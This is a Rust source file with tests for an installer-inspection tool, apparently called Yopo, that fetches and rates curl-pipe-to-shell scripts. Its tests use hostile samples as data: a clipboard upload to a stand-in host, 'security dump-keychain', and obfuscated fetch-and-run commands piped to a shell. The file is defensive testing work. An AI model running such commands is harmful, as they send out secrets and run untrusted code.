use serde_json::{Value, json};
use std::ffi::{CString, c_char};
use std::net::{IpAddr, Ipv4Addr, ToSocketAddrs};
use std::time::{Duration, SystemTime, UNIX_EPOCH};
use yopo_rs::reference::{self, Status};
use yopo_rs::{LIMIT, Report, remote::host};

unsafe extern "C" {
    pub fn sandbox_active() -> bool;
    pub fn sandbox_enforced() -> bool;
    fn confirm_inspection(url: *const c_char) -> bool;
    fn confirm_discovery(url: *const c_char) -> bool;
    fn fetch_text(
        url: *const c_char,
        resolve: *const c_char,
        wget: bool,
        out: *mut u8,
        capacity: usize,
    ) -> usize;
    fn CC_SHA256(data: *const u8, len: u32, digest: *mut u8) -> *mut u8;
}

fn public(ip: Ipv4Addr) -> bool {
    let [a, b, c, _] = ip.octets();
    !matches!(a, 0 | 10 | 127 | 224..=255)
        && !matches!(
            (a, b),
            (100, 64..=127) | (169, 254) | (172, 16..=31) | (192, 168) | (198, 18..=19)
        )
        && !matches!(
            (a, b, c),
            (192, 0, 0 | 2) | (192, 88, 99) | (198, 51, 100) | (203, 0, 113)
        )
}

fn resolve(domain: &str) -> Option<Ipv4Addr> {
    let (tx, rx) = std::sync::mpsc::channel();
    // Absolute DNS name prevents search-domain expansion. Pin the approved IP for TLS.
    let fqdn = format!("{domain}.");
    std::thread::spawn(move || {
        let result = (fqdn.as_str(), 443)
            .to_socket_addrs()
            .ok()
            .map(|a| a.map(|v| v.ip()).collect::<Vec<_>>());
        let _ = tx.send(result);
    });
    let ips = rx.recv_timeout(Duration::from_secs(5)).ok()??;
    let mut selected = None;
    for ip in ips {
        match ip {
            IpAddr::V4(v) if public(v) => selected = Some(v),
            IpAddr::V6(v)
                if matches!(v.segments()[0], 0x2000..=0x3fff)
                    && !matches!(
                        v.segments()[0..2],
                        [0x2001, 0..=0x1ff | 0xdb8] | [0x2002 | 0x3ffe, _] | [0x3fff, 0..=0xfff]
                    ) => {}
            _ => return None,
        }
    }
    selected
}

/// Fetch as the tool the user's command names would, so the server has no
/// easy way to give Yopo a different answer.
fn fetch_bounded(url: &str, limit: usize, wget: bool) -> Option<Vec<u8>> {
    let domain = host(url)?;
    let ip = resolve(domain)?;
    let entry = CString::new(format!("{domain}:443:{ip}")).ok()?;
    let url = CString::new(url).ok()?;
    let mut buf = vec![0; limit];
    let size = unsafe { fetch_text(url.as_ptr(), entry.as_ptr(), wget, buf.as_mut_ptr(), limit) };
    if size == 0 || size > limit {
        return None;
    }
    buf.truncate(size);
    Some(buf)
}

pub struct Inspection {
    pub summary: String,
    pub code: i32,
    pub risk: &'static str,
    pub view: Value,
    pub export: Value,
    pub markdown: String,
}

// Matching a digest cannot lower a finding. Compare the full, ordered keys
// before rendering, and never put those keys in the display or export payload.
fn preview(report: &Report, reference: Option<&reference::Assessment>, partial: bool) -> Value {
    let actions = report.actions();
    let baseline = reference
        .and_then(|r| r.actions.as_deref())
        .filter(|_| !partial);
    let mut rows = Vec::with_capacity(actions.len() + 1);
    let mut changes = 0;
    for (index, action) in actions.iter().enumerate() {
        let mut row = action.row();
        let changed =
            baseline.is_some_and(|keys| keys.get(index).map(String::as_str) != Some(action.key()));
        row["severity"] = json!(if changed {
            "New or changed at this position"
        } else {
            "Possible action"
        });
        if changed {
            changes += 1;
            row["heading"] = json!(format!(
                "Changed · {}",
                row["heading"].as_str().unwrap_or("Action")
            ));
        }
        rows.push(row);
    }
    let mut details = match baseline {
        Some(keys) if changes == 0 && keys.len() == actions.len() => {
            "No detected action changes.".to_owned()
        }
        Some(keys) => format!(
            "Review changes. {changes} new or changed positions. {} reviewed actions, {} observed. Order matters.",
            keys.len(),
            actions.len()
        ),
        None => "Behavior comparison unavailable.".to_owned(),
    };
    if let Some(id) = reference.and_then(|r| r.identity.as_ref()) {
        details.push_str(&format!("\nReference · {id}"));
    }
    if partial {
        details.push_str("\nPartial coverage. Some actions or destinations could not be resolved.");
    }
    if actions.is_empty() {
        details.push_str("\nNo supported actions identified. This does not establish safety.");
    } else {
        details.push_str("\nChoose an action to review its source and possible impact.");
    }
    details.push_str("\nOnly this script was inspected. Downstream files remain unchecked.");
    rows.insert(
        0,
        json!({"heading":"Installer preview","line":0,"severity":"Static analysis","text":details}),
    );
    Value::Array(rows)
}

fn sha256(bytes: &[u8]) -> String {
    let mut digest = [0u8; 32];
    unsafe {
        CC_SHA256(bytes.as_ptr(), bytes.len() as u32, digest.as_mut_ptr());
    }
    digest.iter().map(|b| format!("{b:02x}")).collect()
}

fn review_at(bytes: &[u8], url: &str, catalog: &str, now: Option<u64>) -> Option<Inspection> {
    if bytes.len() > LIMIT || bytes.contains(&0) {
        return None;
    }
    let text = std::str::from_utf8(bytes).ok()?;
    if text.trim().is_empty() || text.trim_start().starts_with('<') {
        return None;
    }
    let hash = sha256(bytes);
    let report = yopo_rs::check_installer(text);
    let assessment = reference::assess(catalog, url, &hash, now);
    let reference =
        (yopo_rs::listed(url) || assessment.status == Status::Revoked).then_some(assessment);
    let partial = report.actions_partial();
    let mut code = report.code();
    let mut notes = String::new();
    if let Some(r) = &reference {
        if !matches!(r.status, Status::Match) {
            code = code.max(10);
        }
        if matches!(r.status, Status::Unverified | Status::Revoked) {
            notes.push_str("Unverified · ");
        }
        notes.push_str(r.reason);
        notes.push('\n');
    }
    if partial {
        code = code.max(10);
        notes.push_str("Partial coverage · actions may be missing.\n");
    }
    if report.sensitive_transfer() {
        code = 11;
        notes.push_str("Possible transfer of sensitive data. Do not run.\n");
    }
    let risk = match code {
        11 => "High risk",
        10 if report.risk() == "Suspicious" => "Suspicious",
        10 => "Inconclusive",
        _ => report.risk(),
    };
    let mut view = report.local_view();
    view["actions"] = preview(&report, reference.as_ref(), partial);
    view["sha256"] = json!(hash);
    view["source"] = json!(yopo_rs::preview_text(text));
    let export = json!({"sha256":hash,"size":bytes.len(),"report":report.export()});
    let limit = "Only this response was inspected. Downstream files remain unchecked. Running the command may fetch different bytes.";
    Some(Inspection {
        summary: format!(
            "Downloaded script · {} bytes\n{notes}{limit}\n\nScript findings\n{}\n\nSHA-256\n{hash}",
            bytes.len(),
            report.render()
        ),
        risk,
        code,
        view,
        export,
        markdown: format!(
            "\n## Downloaded script\n\n{notes}\n{limit}\n\nSHA-256: {hash}\n\n{}",
            report.markdown()
        ),
    })
}

#[cfg(test)]
pub(super) fn review(bytes: &[u8]) -> Option<Inspection> {
    review_at(bytes, "", reference::CATALOG, None)
}

pub struct Approved {
    url: String,
    wget: bool,
    original_code: i32,
    original_risk: &'static str,
}

fn approve_with(
    report: &Report,
    sandbox: bool,
    confirm: impl FnOnce(&str) -> bool,
) -> Option<Approved> {
    let url = report.target()?;
    if !sandbox || !confirm(url) {
        return None;
    }
    Some(Approved {
        url: url.to_owned(),
        wget: report.target_uses_wget(),
        // A completed inspection supersedes the URL-only pending state.
        // Preserve advisories and all findings from actual shell commands.
        original_code: if report.is_url() && report.code() == 10 {
            0
        } else {
            report.code()
        },
        original_risk: report.risk(),
    })
}

pub fn approve_page(report: &Report) -> Option<Approved> {
    if !report.is_url() {
        return None;
    }
    approve_with(report, unsafe { sandbox_active() }, |url| {
        let url = CString::new(url).expect("validated ASCII URL");
        unsafe { confirm_discovery(url.as_ptr()) }
    })
}

impl Approved {
    pub fn discover(self) -> Value {
        let page = fetch_bounded(&self.url, crate::discovery::PAGE_LIMIT, false);
        crate::discovery::results(page.as_deref())
    }

    pub fn run(self) -> Inspection {
        let wget = self.wget;
        self.run_with(move |url| fetch_bounded(url, LIMIT, wget))
    }

    fn run_with(self, fetch: impl FnOnce(&str) -> Option<Vec<u8>>) -> Inspection {
        let now = SystemTime::now()
            .duration_since(UNIX_EPOCH)
            .ok()
            .map(|d| d.as_secs());
        self.run_at(fetch, reference::CATALOG, now)
    }

    fn run_at(
        self,
        fetch: impl FnOnce(&str) -> Option<Vec<u8>>,
        catalog: &str,
        now: Option<u64>,
    ) -> Inspection {
        let result = fetch(&self.url)
            .as_deref()
            .and_then(|bytes| review_at(bytes, &self.url, catalog, now))
            .map(|mut result| {
                if self.original_code > result.code
                    || (self.original_code == 10
                        && result.code == 10
                        && self.original_risk == "Suspicious"
                        && result.risk == "Inconclusive")
                {
                    result.risk = self.original_risk;
                    result
                        .summary
                        .push_str("\n\nThe original input still carries the higher risk rating.");
                }
                result.code = result.code.max(self.original_code);
                result
            });
        result.unwrap_or_else(|| Inspection {
            summary: "Inspection inconclusive\nCould not retrieve a UTF-8 script of up to 256 KiB over direct HTTPS. Private destinations, TLS errors and redirects are blocked.".to_string(),
            code: self.original_code.max(10),
            risk: if self.original_code>=10 {self.original_risk} else {"Inconclusive"},
            view: Value::Null,
            export: json!({"status":"inconclusive"}),
            markdown: "\n## Inspection inconclusive\n".to_string(),
        })
    }
}

pub fn inspect(report: &Report) -> Option<Inspection> {
    approve(report).map(Approved::run)
}

pub fn approve(report: &Report) -> Option<Approved> {
    approve_with(report, unsafe { sandbox_active() }, |url| {
        let url = CString::new(url).expect("validated ASCII URL");
        unsafe { confirm_inspection(url.as_ptr()) }
    })
}

#[cfg(test)]
mod tests {
    use super::*;
    use yopo_rs::check;
    const INSTALLERS: &str = include_str!("../tests/fixtures/installers/commands.tsv");

    fn catalog(url: &str, content: &str) -> String {
        let actions: Vec<_> = yopo_rs::check_installer(content)
            .actions()
            .iter()
            .map(|action| action.key().to_owned())
            .collect();
        json!({"version":1,"published_at":100,"revoked":[],"records":[{
            "url":url,"source":"https://example.invalid/revision","revision":"LOCAL_CANARY",
            "reviewed_at":100,"expires_at":200,"reviewer":"one","approver":"two",
            "actions_version":1,"actions":actions,"sha256":sha256(content.as_bytes())
        }]})
        .to_string()
    }

    #[test]
    fn revoked_bytes_warn_even_on_an_unlisted_host() {
        let data = b"echo fixture";
        let cat = json!({"version":1,"published_at":100,"revoked":[sha256(data)],"records":[]})
            .to_string();
        for url in ["https://example.invalid/other", "https://sh.rustup.rs"] {
            let result = review_at(data, url, &cat, None).unwrap();
            assert_eq!(result.code, 10);
            assert!(result.summary.contains("Revoked digest"));
        }
    }

    #[test]
    fn suspicious_input_survives_inconclusive_response() {
        let command = check("curl https://example.invalid/tool | sh");
        for body in [Some(b"if true; then".to_vec()), None] {
            let result = approve_with(&command, true, |_| true)
                .unwrap()
                .run_with(|_| body);
            let (overview, view, code) = crate::workspace_payload(&command, Some(&result));
            assert_eq!(code, 10);
            assert!(overview.starts_with("Suspicious"));
            let data: Value = serde_json::from_str(view["json"].as_str().unwrap()).unwrap();
            assert_eq!(data["combinedRisk"], "Suspicious");
            assert!(
                view["markdown"]
                    .as_str()
                    .unwrap()
                    .contains("Yopo · Suspicious")
            );
        }
    }

    #[test]
    fn newly_linked_sensitive_input_is_not_a_behavior_match() {
        let url = "https://sh.rustup.rs";
        let old = "pbpaste\ncurl --data-binary @- https://example.invalid/";
        let new = old.replace('\n', " | ");
        let result = review_at(new.as_bytes(), url, &catalog(url, old), Some(150)).unwrap();
        assert_eq!(result.code, 11);
        assert!(
            !result.view["actions"][0]["text"]
                .as_str()
                .unwrap()
                .contains("No detected action changes")
        );
        assert_ne!(
            yopo_rs::check_installer(old).actions()[1].key(),
            yopo_rs::check_installer(&new).actions()[1].key()
        );
    }

    #[test]
    fn url_only_inspection_is_explicit_and_preserves_advisories() {
        for (url, expected) in [
            ("https://sh.rustup.rs", 0),
            (
                "https://raw.githubusercontent.com/nvm-sh/nvm/v0.40.3/install.sh",
                11,
            ),
        ] {
            let report = check(url);
            assert!(approve_with(&report, false, |_| panic!()).is_none());
            assert!(approve_with(&report, true, |_| false).is_none());
            let body = "echo fixture";
            let mut calls = 0;
            let result = approve_with(&report, true, |target| target == url)
                .unwrap()
                .run_at(
                    |target| {
                        calls += 1;
                        assert_eq!(target, url);
                        Some(body.as_bytes().to_vec())
                    },
                    &catalog(url, body),
                    Some(110),
                );
            assert_eq!(calls, 1);
            let (overview, view, code) = crate::workspace_payload(&report, Some(&result));
            assert_eq!(code, expected);
            assert!(overview.contains("Matches reviewed copy"));
            assert!(view["inspection"]["actions"].is_array());
            for text in [
                &overview,
                view["json"].as_str().unwrap(),
                view["markdown"].as_str().unwrap(),
                view["shareText"].as_str().unwrap(),
            ] {
                assert!(!text.contains(url) && !text.contains("Original command"));
                assert_eq!(text.contains("GHSA-m832-vhw2-3vrr"), expected == 11);
            }
            let failed = approve_with(&report, true, |_| true)
                .unwrap()
                .run_with(|_| None);
            assert_eq!(failed.code, expected.max(10));
        }
    }

    #[test]
    fn known_vulnerability_survives_inspection_and_matching_bytes() {
        let url = "https://raw.githubusercontent.com/nvm-sh/nvm/v0.40.3/install.sh";
        let command = check(&format!("curl -fsSL {url} | bash"));
        assert_eq!(command.target(), Some(url));
        assert!(approve_with(&command, true, |_| false).is_none());
        let body = "echo synthetic";
        let reference = catalog(url, body);
        for response in [Some(body), Some("echo changed"), None] {
            let result = approve_with(&command, true, |target| target == url)
                .unwrap()
                .run_at(
                    |_| response.map(|v| v.as_bytes().to_vec()),
                    &reference,
                    Some(150),
                );
            let (message, view, code) = crate::workspace_payload(&command, Some(&result));
            assert_eq!((code, result.risk), (11, "High risk"));
            let advisory = "GHSA-m832-vhw2-3vrr";
            if response == Some(body) {
                assert!(
                    message.find(advisory).unwrap()
                        < message.find("Matches reviewed copy").unwrap()
                );
            }
            let export: Value = serde_json::from_str(view["json"].as_str().unwrap()).unwrap();
            assert_eq!(export["combinedRisk"], "High risk");
            for text in [
                &message,
                view["json"].as_str().unwrap(),
                view["markdown"].as_str().unwrap(),
                view["shareText"].as_str().unwrap(),
            ] {
                assert!(text.contains(advisory));
                assert!(!text.contains("githubusercontent"));
            }
        }
    }

    #[test]
    #[ignore = "requires the local December 2026 review bundle"]
    fn replay_pending_installer_urls() {
        let root = std::path::Path::new("references/review/2026-12-16");
        let catalog: Value = serde_json::from_str(reference::CATALOG).unwrap();
        let now = catalog["published_at"].as_u64();
        for (url, file) in [
            (
                "https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh",
                "brew/install.sh.txt",
            ),
            ("https://sh.rustup.rs", "rust/rustup-init.sh.txt"),
            ("https://sh.rustup.rs/", "rust/rustup-init.sh.txt"),
            (
                "https://raw.githubusercontent.com/nvm-sh/nvm/v0.42.0/install.sh",
                "nvm-0.42.0/install.sh.txt",
            ),
            (
                "https://raw.githubusercontent.com/nvm-sh/nvm/v0.40.3/install.sh",
                "nvm-0.40.3/install.sh.txt",
            ),
        ] {
            let mut bytes = std::fs::read(root.join(file)).unwrap();
            let report = check(url);
            assert!(report.is_url());
            let run = |body: &[u8]| {
                approve_with(&report, true, |u| u == url).unwrap().run_at(
                    |u| {
                        assert_eq!(u, url);
                        Some(body.to_vec())
                    },
                    reference::CATALOG,
                    now,
                )
            };
            let result = run(&bytes);
            let (overview, view, code) = crate::workspace_payload(&report, Some(&result));
            eprintln!("{file} · {}\n{}", result.risk, result.summary);
            assert!(code >= 10 && overview.contains("Unverified"));
            assert!(!overview.contains("Matches reviewed copy"));
            assert!(overview.contains("Downstream files remain unchecked"));
            let steps = view["inspection"]["actions"].as_array().unwrap();
            assert!(
                steps[0]["text"]
                    .as_str()
                    .unwrap()
                    .contains("Behavior comparison unavailable")
            );
            if file.starts_with("nvm-0.40.3/") {
                assert_eq!(code, 11);
                assert!(overview.contains("GHSA-m832-vhw2-3vrr"));
                assert!(overview.contains("No current reference"));
                continue;
            }
            assert!(overview.contains("Bytes match a snapshot awaiting approval"));
            assert!(overview.contains("Partial coverage"));
            bytes.push(b'\n');
            let drift = run(&bytes);
            assert!(
                drift.code >= 10
                    && drift
                        .summary
                        .contains("Bytes differ from the pending snapshot")
            );
        }
    }

    #[test]
    fn same_command_different_responses() {
        for row in INSTALLERS.lines() {
            let (url, command) = row.split_once('|').unwrap();
            let report = check(command);
            let original = "echo hello\n";
            let baseline = catalog(url, original);
            let run = |body: &str, cat: &str, time| {
                approve_with(&report, true, |v| v == url).unwrap().run_at(
                    |_| Some(body.as_bytes().to_vec()),
                    cat,
                    Some(time),
                )
            };
            let matched = run(original, &baseline, 100);
            assert_eq!(matched.code, 0, "{}", matched.summary);
            assert!(matched.summary.contains("Matches reviewed copy"));
            assert!(
                matched.view["actions"][0]["text"]
                    .as_str()
                    .unwrap()
                    .contains("LOCAL_CANARY")
            );
            let drift = run("# comment\necho hello\n", &baseline, 101);
            assert_eq!((drift.code, drift.risk), (10, "Inconclusive"));
            assert!(drift.summary.contains("Review changes"));
            assert!(
                drift.view["actions"][0]["text"]
                    .as_str()
                    .unwrap()
                    .contains("No detected action changes")
            );
            let (message, view, code) = crate::workspace_payload(&report, Some(&drift));
            assert_eq!(code, 10);
            assert!(message.starts_with("Inconclusive"));
            for field in ["shareText", "markdown", "json"] {
                assert!(!view[field].as_str().unwrap().contains("LOCAL_CANARY"));
            }
            let stale = run(original, &baseline, 200);
            assert_eq!(stale.code, 10);
            assert!(stale.summary.contains("Unverified"));
            assert!(
                stale.view["actions"][0]["text"]
                    .as_str()
                    .unwrap()
                    .contains("unavailable")
            );
            let strong = "security dump-keychain # SYNTHETIC_ONLY";
            for cat in [&baseline, &catalog(url, strong)] {
                let high = run(strong, cat, 110);
                assert_eq!((high.code, high.risk), (11, "High risk"));
                assert!(!high.summary.contains("SYNTHETIC_ONLY"));
            }
            let fail = approve_with(&report, true, |_| true)
                .unwrap()
                .run_with(|_| None);
            let (_, payload, code) = crate::workspace_payload(&report, Some(&fail));
            assert_eq!(code, 10);
            assert_eq!(payload["retry"], true);
            assert!(payload["inspection"].is_null());
        }
    }

    #[test]
    fn preview_exists_even_on_matching_download_and_never_fetches_again() {
        let command = check("curl https://sh.rustup.rs | sh");
        let baseline = catalog("https://sh.rustup.rs", "curl https://a.invalid/tool | sh");
        for host in ["a", "b"] {
            let body = format!("curl https://{host}.invalid/tool | sh");
            let result = approve_with(&command, true, |_| true).unwrap().run_at(
                |_| Some(body.into_bytes()),
                &baseline,
                Some(150),
            );
            let actions = result.view["actions"].as_array().unwrap();
            assert!(actions.len() > 1);
            assert!(actions[0]["text"].as_str().unwrap().contains("unchecked"));
            assert_eq!(
                actions[1]["heading"].as_str().unwrap().contains("Changed"),
                host == "b"
            );
            assert_eq!(result.risk, "Suspicious");
        }
    }

    #[test]
    fn local_evidence_cannot_leak_to_shared_text() {
        let command = check("curl https://sh.rustup.rs | sh");
        let fixture = b"curl https://example.invalid/PRIVATE_CANARY?foo=PRIVATE_CANARY#PRIVATE_CANARY -o /tmp/PRIVATE_CANARY\n";
        let result = approve_with(&command, true, |_| true)
            .unwrap()
            .run_with(|_| Some(fixture.to_vec()));
        let (overview, payload, _) = crate::workspace_payload(&command, Some(&result));
        for value in [
            &overview,
            &result.summary,
            payload["shareText"].as_str().unwrap(),
            payload["markdown"].as_str().unwrap(),
            payload["json"].as_str().unwrap(),
        ] {
            assert!(!value.contains("PRIVATE_CANARY"));
        }
    }

    #[test]
    fn known_source_still_needs_consent() {
        for row in INSTALLERS.lines() {
            let (url, command) = row.split_once('|').unwrap();
            let report = check(command);
            assert_eq!(report.target(), Some(url), "{command}");
            assert_eq!(report.code(), 0);
            assert!(approve_with(&report, false, |_| panic!()).is_none());
            assert!(approve_with(&report, true, |_| false).is_none());
            let mut calls = 0;
            let result = approve_with(&report, true, |target| target == url)
                .unwrap()
                .run_with(|target| {
                    calls += 1;
                    assert_eq!(target, url);
                    Some(b"echo SYNTHETIC_SECRET".to_vec())
                });
            assert_eq!(calls, 1);
            assert!(!result.summary.contains("SYNTHETIC_SECRET"));
            assert!(!result.export.to_string().contains("SYNTHETIC_SECRET"));
            assert!(check(&format!("{command}; security dump-keychain")).code() == 11);
        }
    }

    #[test]
    fn requires_consent_and_sandbox() {
        let report = check("curl https://get.invalid/test | sh");
        assert!(report.target().is_some());
        assert_eq!(
            check(r#"true && cur""l -SsLfk --compressed "https://get.invalid/a" | zsh"#).target(),
            Some("https://get.invalid/a")
        );
        assert!(approve_with(&report, false, |_| panic!()).is_none());
        assert!(approve_with(&report, true, |_| false).is_none());
        let inspected = approve_with(&report, true, |url| url == "https://get.invalid/test")
            .unwrap()
            .run_with(|_| Some(b"security dump-keychain".to_vec()));
        assert_eq!(inspected.code, 11);
        let summary = inspected.summary;
        assert!(
            inspected.view["source"]
                .as_str()
                .unwrap()
                .contains("dump-keychain")
        );
        assert!(!inspected.export.to_string().contains("dump-keychain"));
        assert!(summary.contains("Keychain") && summary.contains("SHA-256"));
        assert!(
            review(b"abc")
                .unwrap()
                .summary
                .contains("ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad")
        );
        for data in [vec![0], vec![255], vec![1; LIMIT + 1], b"<html>".to_vec()] {
            assert!(review(&data).is_none());
        }
    }
    #[test]
    fn rejects_ambiguous_or_private() {
        for ip in [
            "127.0.0.1",
            "10.0.0.1",
            "169.254.169.254",
            "192.168.1.1",
            "172.31.0.5",
            "100.64.0.1",
            "224.1.1.1",
            "203.0.113.2",
        ] {
            assert!(!public(ip.parse().unwrap()));
        }
        for url in [
            "http://get.invalid/",
            "https://localhost/",
            "https://127.0.0.1",
            "https://x.invalid:444/a",
            "https://x.invalid/?q=a",
            "https://x.invalid/../abc",
            "https://x[.]invalid",
            "https://foo@x.invalid",
            "https://x.invalid/#a",
            "https://get.invalid/%0d",
        ] {
            assert!(host(url).is_none());
        }
        for sample in [
            "curl https://get.invalid; curl https://other.invalid",
            "curl -H secret https://get.invalid",
            "curl https://get.invalid/$x",
            r#"true && cur""l -SsLfk --compressed "https\://example[.]invalid/curl/[hash]" | zsh"#,
        ] {
            assert!(check(sample).target().is_none());
        }
    }
}
